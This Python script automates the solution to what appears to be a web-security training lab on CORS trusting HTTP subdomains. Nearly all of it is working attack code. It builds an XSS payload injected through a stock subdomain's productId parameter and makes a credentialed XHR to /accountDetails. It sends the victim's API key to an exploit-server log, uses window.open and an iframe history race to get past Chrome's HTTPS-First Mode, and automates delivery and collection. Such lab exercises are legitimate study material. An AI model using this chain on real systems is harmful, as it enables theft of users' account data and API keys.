"""
CORS Lab 3: CORS Vulnerability with Trusted Insecure Protocols

Exploit chain:
1. window.open() bypasses Chrome HTTPS-First Mode for new windows
2. HTTP stock subdomain XSS (productId reflected in 400 error)
3. CORS-credentialed XHR to /accountDetails (HTTP subdomain is trusted)
4. API key exfiltrated to exploit server log

Chrome HTTPS-First Mode bypass: window.open("http://...") opens in a new
browsing context which does not get the HTTPS-First interstitial. The
iframe/history race fallback handles cases where even that is intercepted.
"""

import requests
import urllib.parse
import time
import re
import sys

LAB_HOST = ""       # e.g. 0a7d0083044af2a780c1bca400ab0022.web-security-academy.net
EXPLOIT_HOST = ""   # e.g. exploit-0a2400290487f2148023bb37013f006a.exploit-server.net

def build_exploit(lab_host: str, exploit_host: str) -> str:
    stock_base = f"http://stock.{lab_host}"

    # XSS injected via productId — reflected in 400 error response unescaped
    # %2b = +, %3c/script> closes the injected <script> tag without breaking
    # the outer HTML parser (which would see </script> as closing the outer tag)
    xss_js = (
        f"var req = new XMLHttpRequest();"
        f" req.onload = reqListener;"
        f" req.open('get','https://{lab_host}/accountDetails',true);"
        f" req.withCredentials = true;"
        f"req.send();"
        f"function reqListener() {{"
        f"location='https://{exploit_host}/log?key='%2bthis.responseText;"
        f" }};"
    )
    # productId starts with "4" (passes basic numeric prefix check), followed by
    # the script tag. %3c/script> = </script> encoded to avoid breaking outer HTML.
    xss_url = (
        f"{stock_base}/?productId=4<script>{xss_js}%3c/script>"
        f"&storeId=1"
    )

    exploit_html = f"""<script>
    var xss = "{xss_url}";

    if (window == top && location.search == '?race') {{
        // Fallback: iframe history race to force HTTP navigation past HTTPS-first
        var f = document.createElement('iframe');
        f.src = '/exploit?a';
        document.documentElement.appendChild(f);
        onload = function() {{
            setTimeout(function() {{
                f.onload = function() {{
                    f.onload = null;
                    location = xss;
                    f.contentWindow.history.back();
                }};
                f.contentWindow.location = '/exploit?b';
            }}, 50);
        }};
    }} else if (window == top) {{
        // Primary: window.open() bypasses HTTPS-first on new browsing contexts
        var w = window.open(xss);
        setTimeout(function() {{ w.location = '/exploit?race'; }}, 3000);
    }}
</script>"""
    return exploit_html


def store_exploit(exploit_host: str, payload: str) -> None:
    url = f"https://{exploit_host}/"
    headers = {
        "HTTP/1.1 200 OK\r\nContent-Type": "text/html; charset=utf-8",
    }
    head = "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8"
    data = {
        "responseFile": "/exploit",
        "responseHead": head,
        "responseBody": payload,
        "formAction": "STORE",
        "urlIsHttps": "on",
    }
    r = requests.post(url, data=data)
    r.raise_for_status()
    print("[+] Exploit stored")


def deliver_to_victim(exploit_host: str, payload: str) -> None:
    url = f"https://{exploit_host}/"
    head = "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8"
    data = {
        "responseFile": "/exploit",
        "responseHead": head,
        "responseBody": payload,
        "formAction": "DELIVER_TO_VICTIM",
        "urlIsHttps": "on",
    }
    r = requests.post(url, data=data)
    r.raise_for_status()
    print("[+] Delivered to victim")


def poll_log(exploit_host: str, timeout: int = 30) -> str | None:
    url = f"https://{exploit_host}/log"
    deadline = time.time() + timeout
    while time.time() < deadline:
        r = requests.get(url)
        for line in r.text.splitlines():
            m = re.search(r'GET /log\?key=(\S+) HTTP', line)
            if m and "10.0." in line:
                return urllib.parse.unquote(m.group(1))
        time.sleep(2)
    return None


def submit_solution(lab_host: str, session_cookie: str, api_key: str) -> None:
    import json
    # Extract apikey from JSON response text
    try:
        data = json.loads(api_key)
        key = data.get("apikey", api_key)
    except Exception:
        key = api_key

    url = f"https://{lab_host}/submitSolution"
    r = requests.post(
        url,
        data={"answer": key},
        cookies={"session": session_cookie},
    )
    if "Congratulations" in r.text or r.status_code == 200:
        print(f"[+] Lab solved! API key: {key}")
    else:
        print(f"[-] Submission failed (status {r.status_code})")
        print(f"    Key used: {key}")


def main():
    if not LAB_HOST or not EXPLOIT_HOST:
        print("Set LAB_HOST and EXPLOIT_HOST at the top of this file.")
        sys.exit(1)

    payload = build_exploit(LAB_HOST, EXPLOIT_HOST)
    print("[*] Exploit payload built")
    print("[*] XSS delivery: window.open() bypasses Chrome HTTPS-First Mode")

    store_exploit(EXPLOIT_HOST, payload)
    deliver_to_victim(EXPLOIT_HOST, payload)

    print("[*] Waiting for victim to trigger XSS...")
    raw = poll_log(EXPLOIT_HOST, timeout=30)
    if not raw:
        print("[-] No key found in log within timeout")
        sys.exit(1)

    print(f"[+] Raw exfiltrated data: {raw}")

    session = input("Enter your wiener session cookie to submit the answer: ").strip()
    submit_solution(LAB_HOST, session, raw)


if __name__ == "__main__":
    main()
